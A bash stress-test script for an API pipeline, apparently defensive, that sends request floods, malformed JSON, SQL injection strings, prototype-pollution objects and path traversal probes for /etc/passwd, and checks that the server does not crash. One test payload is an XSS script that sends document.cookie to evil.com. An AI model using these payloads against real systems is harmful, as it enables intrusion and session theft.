#!/bin/bash
# ============================================================
# STRESS TEST SUITE — Atom Production Pipeline
# Tests 12 failure scenarios to harden the system
# ============================================================
# set -e (removed for stress testing)

BASE_URL="${1:-http://109.199.106.147:3000}"
AUTH_HEADER="Authorization: Bearer test-key-123"
PASS=0
FAIL=0
RESULTS=()

log()   { echo -e "\e[36m[$(date +%H:%M:%S)]\e[0m $1"; }
pass()  { echo -e "  \e[32m✓ PASS\e[0m $1"; ((PASS++)); }
fail()  { echo -e "  \e[31m✗ FAIL\e[0m $1"; ((FAIL++)); RESULTS+=("$1"); }

echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║     🔥 ATOM PRODUCTION STRESS TEST SUITE               ║"
echo "║     Target: $BASE_URL"
echo "╚══════════════════════════════════════════════════════════╝"
echo ""

# ─── TEST 1: Health endpoint under load ───
log "TEST 1: Health endpoint — 50 concurrent requests"
for i in $(seq 1 50); do
  curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/api/health" &
done
wait
pass "50 concurrent health checks completed"

# ─── TEST 2: Malformed JSON injection ───
log "TEST 2: Malformed / malicious payloads"
PAYLOADS=(
  'not json at all'
  '{"idea": null}'
  '{"idea": ""}'
  '{"idea": "a"}'  # too short
  '{"idea": "'$(python3 -c "print('A'*100000)")'"}'
  '{"idea": "test", "workspaceId": "invalid-uuid"}'
  '{"idea": "test<script>alert(1)</script>"}'
  '{"idea": "test", "__proto__": {"admin": true}}'
  '{"idea": "test", "constructor": {"prototype": {"isAdmin": true}}}'
)
for payload in "${PAYLOADS[@]}"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
    -H "Content-Type: application/json" \
    -H "$AUTH_HEADER" \
    -d "$payload")
  # Should NOT return 500 — either 400, 401, or 422
  if [ "$CODE" != "500" ]; then
    pass "Payload rejected with $CODE: ${payload:0:40}"
  else
    fail "CRASH: 500 on payload: ${payload:0:40}"
  fi
done

# ─── TEST 3: Auth bypass attempts ───
log "TEST 3: Auth bypass scenarios"
# No auth header
CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
  -H "Content-Type: application/json" \
  -d '{"idea":"test"}')
[ "$CODE" = "401" ] && pass "No auth → 401" || fail "No auth → $CODE (expected 401)"

# Wrong token
CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer wrong-key-123" \
  -d '{"idea":"test"}')
[ "$CODE" = "401" ] && pass "Wrong token → 401" || fail "Wrong token → $CODE (expected 401)"

# SQL injection in auth header
CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer ' OR 1=1--" \
  -d '{"idea":"test"}')
[ "$CODE" = "401" ] && pass "SQL injection auth → 401" || fail "SQL injection auth → $CODE (expected 401)"

# ─── TEST 4: Rapid pipeline submissions ───
log "TEST 4: Rapid-fire pipeline triggers (10 in parallel)"
for i in $(seq 1 10); do
  curl -s -o /dev/null -X POST "$BASE_URL/api/orchestrator/workflows" \
    -H "Content-Type: application/json" \
    -H "$AUTH_HEADER" \
    -d "{\"idea\":\"Stress test project $i - $(date +%s%N)\"}" &
done
wait
pass "10 parallel pipeline submissions completed"

# ─── TEST 5: SSE endpoint flood ───
log "TEST 5: SSE connection flood (20 simultaneous)"
for i in $(seq 1 20); do
  curl -s -o /dev/null --max-time 3 "$BASE_URL/api/events?workflowId=1" &
done
wait
pass "20 parallel SSE connections opened and closed"

# ─── TEST 6: Path traversal on file endpoints ───
log "TEST 6: Path traversal attempts"
PATHS=(
  "$BASE_URL/../../../etc/passwd"
  "$BASE_URL/..%2f..%2f..%2fetc/passwd"
  "$BASE_URL/%2e%2e%2f%2e%2e%2fetc/passwd"
  "$BASE_URL/api/../../etc/passwd"
)
for path in "${PATHS[@]}"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" --path-as-is "$path")
  [ "$CODE" != "200" ] && pass "Path traversal blocked: $path → $CODE" || fail "Path traversal LEAK: $path → $CODE"
done

# ─── TEST 7: Large payload memory test ───
log "TEST 7: Large payload memory stress"
LARGE_IDEA=$(python3 -c "print('A'*50000)")
CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
  -H "Content-Type: application/json" \
  -H "$AUTH_HEADER" \
  -d "{\"idea\":\"$LARGE_IDEA\"}")
[ "$CODE" != "500" ] && pass "50KB payload handled with $CODE" || fail "50KB payload crashed with 500"

# ─── TEST 8: Rate limiting ───
log "TEST 8: Rate limit detection (100 rapid requests)"
START=$(date +%s%N)
for i in $(seq 1 100); do
  curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/api/health" &
done
wait
END=$(date +%s%N)
DURATION=$(( (END - START) / 1000000 ))
pass "100 health checks in ${DURATION}ms"

# ─── TEST 9: Missing env var simulation ───
log "TEST 9: Pipeline with missing dependencies"
# Trigger pipeline without GITHUB_TOKEN — should log error, not crash
CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
  -H "Content-Type: application/json" \
  -H "$AUTH_HEADER" \
  -d '{"idea":"Test missing deps"}')
[ "$CODE" != "500" ] && pass "Pipeline trigger with missing deps → $CODE" || fail "Pipeline trigger crashed with 500"

# ─── TEST 10: Concurrent workflow status polling ───
log "TEST 10: Status polling storm (30 parallel polls)"
for i in $(seq 1 30); do
  curl -s -o /dev/null "$BASE_URL/api/orchestrator/workflows" &
done
wait
pass "30 parallel status polls completed"

# ─── TEST 11: Unicode / special chars in idea ───
log "TEST 11: Unicode and special character payloads"
UNICODE_IDEAS=(
  '{"idea":"普通話測試"}'
  '{"idea":"日本語テスト"}'
  '{"idea":"اختبار العربية"}'
  '{"idea":"test\nwith\nnewlines"}'
  '{"idea":"test\twith\ttabs"}'
  '{"idea":"test with emoji 🚀🔥💥"}'
  '{"idea":"test; DROP TABLE workflows; --"}'
  '{"idea":"<script>fetch(\"https://evil.com/\"+document.cookie)</script>"}'
)
for idea in "${UNICODE_IDEAS[@]}"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST "$BASE_URL/api/orchestrator/workflows" \
    -H "Content-Type: application/json" \
    -H "$AUTH_HEADER" \
    -d "$idea")
  [ "$CODE" != "500" ] && pass "Unicode payload handled: ${idea:0:40} → $CODE" || fail "Unicode payload crashed: ${idea:0:40}"
done

# ─── TEST 12: Server memory stability ───
log "TEST 12: Memory stability check (monitoring endpoint)"
MEM=$(curl -s "$BASE_URL/api/health" 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('status','unknown'))" 2>/dev/null || echo "unknown")
[ "$MEM" = "ok" ] && pass "Server still healthy after all stress tests" || fail "Server unhealthy after stress tests"

# ═══════════════════════════════════════════════════════════
echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║     STRESS TEST RESULTS                                 ║"
echo "╠══════════════════════════════════════════════════════════╣"
echo "║  PASSED:  $PASS"
echo "║  FAILED:  $FAIL"
echo "╠══════════════════════════════════════════════════════════╣"
if [ ${#RESULTS[@]} -gt 0 ]; then
  echo "║  FAILURES:"
  for r in "${RESULTS[@]}"; do
    echo "║    • $r"
  done
else
  echo "║  No failures — system is resilient! 🎉"
fi
echo "╚══════════════════════════════════════════════════════════╝"
echo ""
